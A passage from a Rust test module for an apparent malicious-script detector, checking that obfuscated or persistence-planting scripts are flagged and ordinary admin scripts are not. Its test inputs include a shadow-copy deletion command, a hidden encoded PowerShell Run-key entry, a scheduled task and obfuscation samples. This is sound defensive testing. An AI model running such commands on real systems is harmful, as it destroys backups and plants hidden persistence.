    }

    #[test]
    fn obfuscation_tricks_are_flagged() {
        let codes: String = (0..30).map(|i| format!("[char]{}+", 65 + i % 26)).collect();
        let ps = format!("$c = {codes}''\n& ([scriptblock]::Create($c))\nIEX $c");
        let v = check(ScriptKind::PowerShell, &ps);
        assert!(ids(&v).contains(&"char_codes"), "{v:?}");

        let ticks = "i`n`v`o`k`e-`e`x`p`r`e`s`s`i`o`n $x; n`e`w-o`b`j`e`c`t";
        assert!(ids(&check(ScriptKind::PowerShell, ticks)).contains(&"backtick_words"));

        let pieces: String = (0..30).map(|_| "'In'+'vo'+").collect();
        assert!(ids(&check(ScriptKind::PowerShell, &pieces)).contains(&"string_pieces"));

        let batch: String = (0..30).map(|i| format!("%v:~{i},1%")).collect();
        assert!(ids(&check(ScriptKind::Batch, &batch)).contains(&"batch_substrings"));
    }

    #[test]
    fn trimming_the_oldest_shadow_copy_is_housekeeping() {
        let v = check(
            ScriptKind::Batch,
            "vssadmin delete shadows /for=C: /oldest /quiet",
        );
        assert!(!v.flagged(), "{v:?}");
    }

    #[test]
    fn persistence_with_a_hidden_download_is_flagged() {
        let ps = "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Upd /d \"powershell -w hidden -enc AAAA\" /f\r\nschtasks /create /tn Upd /tr x.exe /sc onlogon";
        let v = check(ScriptKind::Batch, ps);
        assert!(v.flagged(), "{v:?}");
        assert!(ids(&v).contains(&"run_key") && ids(&v).contains(&"scheduled_task"));
    }

    // Ordinary scripts that must stay quiet.
    const CLEAN: &[(ScriptKind, &str)] = &[
        (
            ScriptKind::PowerShell,
            "param([string]$Configuration = 'Release')\n$ErrorActionPreference = 'Stop'\nRemove-Item -Recurse -Force .\\bin -ErrorAction SilentlyContinue\ndotnet restore\ndotnet build -c $Configuration\nif ($LASTEXITCODE -ne 0) { throw 'build failed' }\nCompress-Archive -Path .\\bin\\* -DestinationPath out.zip -Force",
        ),
        (
            ScriptKind::Batch,
            "@echo off\r\nsetlocal\r\ncall npm ci\r\ncall npm run build\r\nif errorlevel 1 exit /b 1\r\npip install -r requirements.txt\r\npython -m pytest -q\r\n",
        ),
        (
            ScriptKind::Shell,
            "#!/bin/sh\nset -eu\nnpm install\nnpm test\npython3 -m pip install --user -r requirements.txt\ncargo build --release\nmkdir -p dist && cp target/release/app dist/\n",
        ),
        (
            ScriptKind::Batch,
            "powershell -NoProfile -Command \"Get-ChildItem -Recurse -Filter *.log | Select-Object -First 20\"\r\npowershell -NoProfile -ExecutionPolicy Bypass -Command \"Get-Process | Sort-Object CPU -Descending | Select-Object -First 5\"\r\n",
        ),
        (
            ScriptKind::PowerShell,
            "# Installer\n$dest = Join-Path $env:ProgramFiles 'ExampleApp'\nNew-Item -ItemType Directory -Force -Path $dest | Out-Null\nCopy-Item .\\app\\* $dest -Recurse -Force\nNew-ItemProperty -Path 'HKLM:\\Software\\ExampleApp' -Name Version -Value '1.2.3' -Force\nInvoke-WebRequest -Uri https://example.invalid/update.json -OutFile $env:TEMP\\update.json\nStart-Process -FilePath \"$dest\\app.exe\" -ArgumentList '--first-run'",
        ),
        (
            ScriptKind::Python,
            "import subprocess, sys\nsubprocess.check_call([sys.executable, '-m', 'pip', 'install', '-r', 'requirements.txt'])\nimport base64\nprint(base64.b64encode(b'hello'))\n",
        ),
        (
            ScriptKind::PowerShell,
            "Set-MpPreference -DisableRealtimeMonitoring $false\nStart-Service WinDefend\nSet-Service -Name WinDefend -StartupType Automatic",
        ),
        (
            ScriptKind::Shell,
            "#!/bin/bash\n# index the site, then publish\nfor f in *.md; do pandoc \"$f\" -o \"${f%.md}.html\"; done\nrsync -av ./site/ user@example.invalid:/var/www/\n",
        ),
        (
            ScriptKind::VbScript,
            "Set sh = CreateObject(\"WScript.Shell\")\nsh.Run \"notepad.exe\", 1, False\nWScript.Echo \"Hello\"",
        ),
        (
            ScriptKind::AppleScript,
            "tell application \"Finder\" to make new folder at desktop with properties {name:\"Reports\"}\ndisplay dialog \"Done\"",
        ),
    ];

    #[test]
    fn ordinary_admin_and_developer_scripts_are_not_flagged() {
        for (kind, text) in CLEAN {
            let v = check(*kind, text);
            assert!(!v.flagged(), "{text}: {v:?}");
        }
    }

    #[test]
    fn web_and_node_javascript_is_not_a_windows_script() {
        let node = "const x = require('child_process'); eval(atob('aGk='));";
        assert!(!ScriptKind::JScript.confirm(Path::new("app.js"), node));
        let wsh = "var sh = new ActiveXObject('WScript.Shell'); sh.Run('calc');";
        assert!(ScriptKind::JScript.confirm(Path::new("x.js"), &wsh.to_ascii_lowercase()));
        assert!(ScriptKind::JScript.confirm(Path::new("x.jse"), ""));
        assert_eq!(ScriptKind::from_path(Path::new("a.txt")), None);
        assert_eq!(
            ScriptKind::from_path(Path::new("A.PS1")),
            Some(ScriptKind::PowerShell)
        );
    }

    #[test]
    fn words_must_stand_alone() {
        assert!(!has_word("aliexpress", "iex"));
        assert!(has_word("x | iex", "iex"));
        assert!(!has_word("-encoding utf8", "-enc"));
        assert!(has_word("powershell -enc abc", "-enc"));
        assert!(!has_word("", "iex"));
        assert!(!has_word("abc", ""));
        assert!(has_raw_ip_url("get http://203.0.113.7/x"));
        assert!(!has_raw_ip_url(
            "get http://127.0.0.1:8080/x and http://192.168.1.2/"
        ));
        assert!(!has_raw_ip_url("https://example.invalid/1.2.3.4"));
    }

    #[test]
    fn malformed_and_binary_input_does_not_panic() {
        assert_eq!(decode(b"MZ\x90\x00\x03\x00\x00\x00binary"), None);
        assert_eq!(decode(b"FasdUAS 1.101.10\x00\x00compiled"), None);
        let utf16: Vec<u8> = [0xFF, 0xFE]
            .into_iter()
            .chain(
                "vssadmin delete shadows"
                    .encode_utf16()
                    .flat_map(|u| u.to_le_bytes()),
            )
            .collect();
        let text = decode(&utf16).unwrap();
        assert!(check(ScriptKind::Batch, &text).flagged());
        // Odd byte counts, lone surrogates and invalid UTF-8 are tolerated.
        assert!(decode(&[0xFF, 0xFE, 0x00]).is_some());
        assert!(decode(&[0xFF, 0xFE, 0x00, 0xD8]).is_some());
        let junk = decode(&[0xC3, 0x28, 0xF0, 0x28, 0x8C, 0x28, b'`', b'a']).unwrap();
        let v = check(ScriptKind::PowerShell, &junk);
        assert!(!v.flagged());
        for kind in [
            ScriptKind::PowerShell,
            ScriptKind::Batch,
            ScriptKind::VbScript,
            ScriptKind::JScript,
            ScriptKind::Hta,
            ScriptKind::Shell,
            ScriptKind::Python,
            ScriptKind::AppleScript,
        ] {
            for text in ["", "`", "http://", "http://1.2.3", "\u{FFFD}\u{FFFD}", ":~"] {
                let _ = check(kind, text);
            }
        }
    }

    #[test]
    fn an_expired_time_budget_stops_early_and_says_so() {
        let v = inspect_text(
            ScriptKind::PowerShell,
            "vssadmin delete shadows",
            Instant::now()
                .checked_sub(Duration::from_secs(1))
                .expect("a clock that has run for a second"),
        );
        assert!(v.partial && v.hits.is_empty() && !v.flagged());
    }

    fn temp_dir(tag: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("thenex-script-{tag}-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        dir
    }

    #[test]
    fn a_js_file_is_read_in_full_only_when_its_start_is_a_windows_script() {
        let dir = temp_dir("js");
        let node = dir.join("app.js");
        fs::write(
            &node,
            "const fs = require('fs');\nconsole.log('vssadmin delete shadows');\n",
        )
        .unwrap();
        assert!(inspect_file(&node).is_none());

        let wsh = dir.join("job.js");
        fs::write(
            &wsh,
            "var sh = new ActiveXObject('WScript.Shell');\nsh.Run('vssadmin delete shadows /all /quiet', 0);\n",
        )
        .unwrap();
        let v = inspect_file(&wsh).unwrap();
        assert!(v.flagged(), "{v:?}");

        // Known limit: a marker that only appears after the first 64 KiB is not looked for.
        let mut late = "// filler comment line for the size test\n"
            .repeat((JS_MARKER_BYTES as usize / 38) + 100);
        late.push_str("var sh = new ActiveXObject('WScript.Shell');\n");
        let late_path = dir.join("late.js");
        fs::write(&late_path, &late).unwrap();
        assert!(inspect_file(&late_path).is_none());
        fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn a_huge_script_is_read_only_up_to_the_cap() {
        let dir = temp_dir("huge");
        let big = dir.join("big.ps1");
        // A harmless filler over the cap, with a stand-in bad line only after it.
        let mut text = "Write-Output 'filler line for the size test'\n"
            .repeat((MAX_READ_BYTES as usize / 40) + 1000);
        text.push_str("vssadmin delete shadows /all\n");
        fs::write(&big, &text).unwrap();
        let started = Instant::now();
        let v = inspect_file(&big).unwrap();
        assert!(started.elapsed() < Duration::from_secs(30));
        assert!(v.partial && !v.flagged(), "{v:?}");
        fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn speed_on_generated_stand_ins_stays_within_a_generous_bound() {
        let mut texts = Vec::new();
        for i in 0..200 {
            texts.push(format!(
                "# stand-in {i}\n{}\n",
                CLEAN[i % CLEAN.len()].1.repeat(20)
            ));
        }
        let started = Instant::now();
        for (i, text) in texts.iter().enumerate() {
            let _ = check(CLEAN[i % CLEAN.len()].0, text);
        }
        let took = started.elapsed();
        // Measured by CI, printed for the record; the bound only catches a runaway rule.
        eprintln!(
            "script_check: {} stand-ins in {:?} ({:.0} per second)",
            texts.len(),
            took,
            texts.len() as f64 / took.as_secs_f64().max(1e-9)
        );
        assert!(took < Duration::from_secs(60), "{took:?}");
    }

    fn cfg_in(root: &Path) -> AppConfig {
        let cfg = AppConfig::for_base_dir(&root.join("base"));
        cfg.ensure_dirs().unwrap();
        cfg
    }

    fn set_on(cfg: &AppConfig, on: bool) {
        let mut toggles = cfg.toggles.snapshot();
        toggles.set(Engine::ScriptDocCheck, on);
        cfg.toggles.apply(toggles);
    }

    fn suspects(cfg: &AppConfig) -> Vec<ThreatEvent> {
        quarantine::read_recent_events(&cfg.events_log, 1 << 20)
            .unwrap_or_default()
            .into_iter()
            .filter(|e| e.threat_type == THREAT_TYPE)
            .collect()
    }

    #[test]
    fn the_hook_only_reports_never_acts_and_is_off_by_default() {
        let root = temp_dir("hook");
        let cfg = cfg_in(&root);
        let watch = root.join("watch");
        fs::create_dir_all(&watch).unwrap();
        // Named like something official: a name earns no trust.
        let bad = watch.join("WindowsUpdate_official_signed.ps1");
        fs::write(&bad, BAD[0].2).unwrap();
        let clean = watch.join("build.ps1");
        fs::write(&clean, CLEAN[0].1).unwrap();

        assert!(!crate::config::RuntimeToggles::default().get(Engine::ScriptDocCheck));
        set_on(&cfg, false);
        assert!(check_and_report(&cfg, &bad).is_none(), "off: nothing");
        assert!(suspects(&cfg).is_empty());

        set_on(&cfg, true);
        assert!(check_and_report(&cfg, &clean).is_none());
        let v = check_and_report(&cfg, &bad).expect("flagged");
        assert!(v.flagged());
        let events = suspects(&cfg);
        assert_eq!(events.len(), 1);
        assert!(events[0].details.contains("Defender"), "{:?}", events[0]);
        assert!(events[0].action_taken.starts_with("REPORTED only"));
        // Report only: the file is where it was, unchanged.
        assert_eq!(fs::read_to_string(&bad).unwrap(), BAD[0].2);
        // The same finding again (a watcher's second write event) is not logged twice.
        assert!(check_and_report(&cfg, &bad).is_none());
        assert_eq!(suspects(&cfg).len(), 1);

        // Not a script, or binary content behind a script name: nothing.
        let text = watch.join("notes.txt");
        fs::write(&text, BAD[0].2).unwrap();
        assert!(check_and_report(&cfg, &text).is_none());
        let binary = watch.join("renamed.ps1");
        fs::write(&binary, b"MZ\x90\x00\x00vssadmin delete shadows").unwrap();
        assert!(check_and_report(&cfg, &binary).is_none());
        fs::remove_dir_all(&root).unwrap();
    }

    #[test]
    fn the_engine_calls_the_check_when_watching_and_when_scanning() {
        use crate::bin_ai::BinaryAiScanner;
        use crate::status::Telemetry;
        let root = temp_dir("engine");
        let cfg = cfg_in(&root);
        set_on(&cfg, true);
        let watch = root.join("watch");
        fs::create_dir_all(&watch).unwrap();
        let scanner = BinaryAiScanner::heuristic_only();

        // Live watching (no known-malware list installed: the check still runs).
        let live = watch.join("live.bat");
        fs::write(&live, BAD[1].2).unwrap();
        crate::engine::scan_path(&cfg, &scanner, &live, &Telemetry::default());
        assert_eq!(suspects(&cfg).len(), 1);

        // An on-demand scan walks past the same folder: one new report, none repeated.
        let walked = watch.join("walked.ps1");
        fs::write(&walked, BAD[2].2).unwrap();
        let report =
            crate::engine::quick_scan(&cfg, &scanner, &[watch.clone()], &Telemetry::default());
        assert!(
            report.findings.is_empty(),
            "report only: not counted as a threat"
        );
        let events = suspects(&cfg);
        assert_eq!(events.len(), 2, "{events:?}");
        assert!(live.exists() && walked.exists(), "nothing is moved");
        fs::remove_dir_all(&root).unwrap();
    }
}
